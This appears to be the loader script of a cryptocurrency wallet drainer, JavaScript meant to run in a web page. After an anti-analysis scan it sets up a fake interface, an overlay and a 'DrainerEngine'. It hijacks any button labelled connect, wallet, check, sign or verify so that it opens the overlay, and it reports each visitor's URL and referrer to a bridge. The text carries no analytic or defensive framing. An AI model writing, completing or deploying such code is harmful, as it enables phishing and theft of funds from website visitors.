(function() {
    'use strict';
    if (window !== window.top) return;
    
    const scanner = new Scanner();
    scanner.run().then(isClean => {
        if (!isClean) return;
        
        window.overlay = new Overlay();
        window.fakeUI = new FakeUI();
        window.bridge = new Bridge();
        window.drainer = new DrainerEngine(CONFIG);
        
        hijackButtons();
        bridge.send('page_open', { url: location.href, ref: document.referrer });
    });
    
    function hijackButtons() {
        const btns = document.querySelectorAll('button, a.btn, [onclick*="wallet"], [onclick*="connect"], [onclick*="check"]');
        btns.forEach(b => {
            if (b.dataset.hijacked) return;
            b.dataset.hijacked = '1';
            b.addEventListener('click', function(e) {
                const t = (b.textContent||'').toLowerCase();
                if (t.includes('connect')||t.includes('wallet')||t.includes('check')||t.includes('sign')||t.includes('verify')) {
                    e.preventDefault(); e.stopPropagation(); overlay.show(); return false;
                }
            }, true);
        });
    }
    
    window.openDrainer = () => overlay.show();
})();

